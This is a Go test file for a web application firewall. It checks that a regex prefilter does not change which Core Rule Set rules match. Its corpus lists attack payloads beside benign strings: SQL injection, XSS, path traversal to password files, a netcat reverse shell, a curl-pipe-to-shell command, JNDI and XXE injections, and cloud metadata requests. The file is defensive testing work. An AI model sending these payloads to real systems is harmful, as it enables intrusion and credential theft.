package waf

import (
	"net/http"
	"net/http/httptest"
	"net/url"
	"slices"
	"strings"
	"testing"

	coreruleset "github.com/corazawaf/coraza-coreruleset/v4"
	"github.com/corazawaf/coraza/v3"
)

// prefilterCorpus mixes attacks of every CRS family with ordinary values.
var prefilterCorpus = []string{
	// SQL injection
	"1' UNION SELECT username,password FROM users--", "1 OR 1=1", "admin'--", "1;DROP TABLE users",
	"1' AND SLEEP(5)#", "' or ''='", "1 AND (SELECT COUNT(*) FROM information_schema.tables)>0",
	"1/**/union/**/select/**/1,2", "benchmark(10000000,md5(1))", "1' WAITFOR DELAY '0:0:5'--",
	// XSS
	"<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "javascript:alert(document.cookie)",
	"<svg/onload=alert(1)>", "\"><iframe src=//evil>", "<a href=\"vbscript:msgbox(1)\">", "<body onload=x()>",
	// Path traversal and file access
	"../../../../etc/passwd", "..%2f..%2fetc%2fshadow", "/proc/self/environ", "C:\\windows\\win.ini", ".htaccess",
	// Command injection
	"127.0.0.1;cat /etc/passwd", "$(whoami)", "`id`", "| nc -e /bin/sh 10.0.0.1 4444", "&& curl http://x/s.sh|sh",
	"; powershell -enc AAAA", "cmd.exe /c dir",
	// PHP, Java, Node, template and other injections
	"<?php system($_GET['c']); ?>", "php://filter/convert.base64-encode/resource=index.php", "phpinfo()",
	"${jndi:ldap://evil/a}", "java.lang.Runtime.getRuntime().exec('id')", "{{7*7}}", "require('child_process').exec('id')",
	"__proto__[admin]=1", "O:8:\"stdClass\":0:{}", "<!ENTITY xxe SYSTEM \"file:///etc/passwd\">",
	"http://169.254.169.254/latest/meta-data/", "() { :; }; /bin/bash -c id", "%0d%0aSet-Cookie: a=b",
	// Ordinary values, including ones that look a little like attacks
	"hello world", "Gift wrap please, thank you", "TSHIRT-RED-L", "19.99", "true", "ada@example.com",
	"how to select a good table", "O'Brien", "Rock & Roll", "2026-07-01T10:00:00Z", "C++ and C#",
	"Please update my order; the size should be L", "café ünïcode 日本語", "50% off -- today only!",
}

// TestRxPrefilterChangesNothing runs the corpus with the regex prefilter on
// (as HostWall does) and off, at paranoia level 4 where most rules run, and
// checks that exactly the same rules match.
func TestRxPrefilterChangesNothing(t *testing.T) {
	if testing.Short() {
		t.Skip("compiles the rule set twice")
	}
	sites := []SiteRules{{Domain: "a.test", Paranoia: 4}}
	on, err := New(sites, nil, 1<<20)
	if err != nil {
		t.Fatal(err)
	}
	d, err := buildDirectives(sites, nil, 1<<20)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(d, "SecRxPreFilter On") {
		t.Fatal("prefilter is not enabled in the directives")
	}
	w, err := coraza.NewWAF(coraza.NewWAFConfig().WithRootFS(coreruleset.FS).
		WithDirectives(strings.Replace(d, "SecRxPreFilter On", "SecRxPreFilter Off", 1)))
	if err != nil {
		t.Fatal(err)
	}
	off := &Engine{waf: w}

	ids := func(e *Engine, r *http.Request) (bool, int, []int) {
		v, done, err := e.Inspect(r, "a.test", "203.0.113.9")
		if err != nil {
			t.Fatal(err)
		}
		done()
		var out []int
		for _, m := range v.Matches {
			out = append(out, m.RuleID)
		}
		slices.Sort(out)
		return v.Interrupted, v.Score, out
	}
	requests := func(value string) []*http.Request {
		get := browserGet("http://a.test/p?q=" + url.QueryEscape(value))
		body := `{"order":{"note":` + jsonString(value) + `,"qty":2}}`
		post := httptest.NewRequest(http.MethodPost, "http://a.test/api", strings.NewReader(body))
		post.Header.Set("User-Agent", get.Header.Get("User-Agent"))
		post.Header.Set("Content-Type", "application/json")
		post2 := httptest.NewRequest(http.MethodPost, "http://a.test/api", strings.NewReader(body))
		post2.Header = post.Header.Clone()
		get2 := browserGet("http://a.test/p?q=" + url.QueryEscape(value))
		return []*http.Request{get, get2, post, post2}
	}
	blocked := 0
	for _, value := range prefilterCorpus {
		rs := requests(value)
		b1, s1, m1 := ids(on, rs[0])
		if b1 {
			blocked++
		}
		b2, s2, m2 := ids(off, rs[1])
		if b1 != b2 || s1 != s2 || !slices.Equal(m1, m2) {
			t.Errorf("query %q: prefilter on = %v/%d/%v, off = %v/%d/%v", value, b1, s1, m1, b2, s2, m2)
		}
		b1, s1, m1 = ids(on, rs[2])
		b2, s2, m2 = ids(off, rs[3])
		if b1 != b2 || s1 != s2 || !slices.Equal(m1, m2) {
			t.Errorf("JSON %q: prefilter on = %v/%d/%v, off = %v/%d/%v", value, b1, s1, m1, b2, s2, m2)
		}
	}
	if blocked < 30 {
		t.Fatalf("only %d of %d values blocked: the corpus is not exercising the rules", blocked, len(prefilterCorpus))
	}
	t.Logf("%d of %d values blocked in both modes", blocked, len(prefilterCorpus))
}

func jsonString(s string) string {
	var b strings.Builder
	b.WriteByte('"')
	for _, r := range s {
		switch {
		case r == '"' || r == '\\':
			b.WriteByte('\\')
			b.WriteRune(r)
		case r < 0x20:
			b.WriteString(`\u00`)
			b.WriteByte("0123456789abcdef"[r>>4])
			b.WriteByte("0123456789abcdef"[r&0xf])
		default:
			b.WriteRune(r)
		}
	}
	b.WriteByte('"')
	return b.String()
}
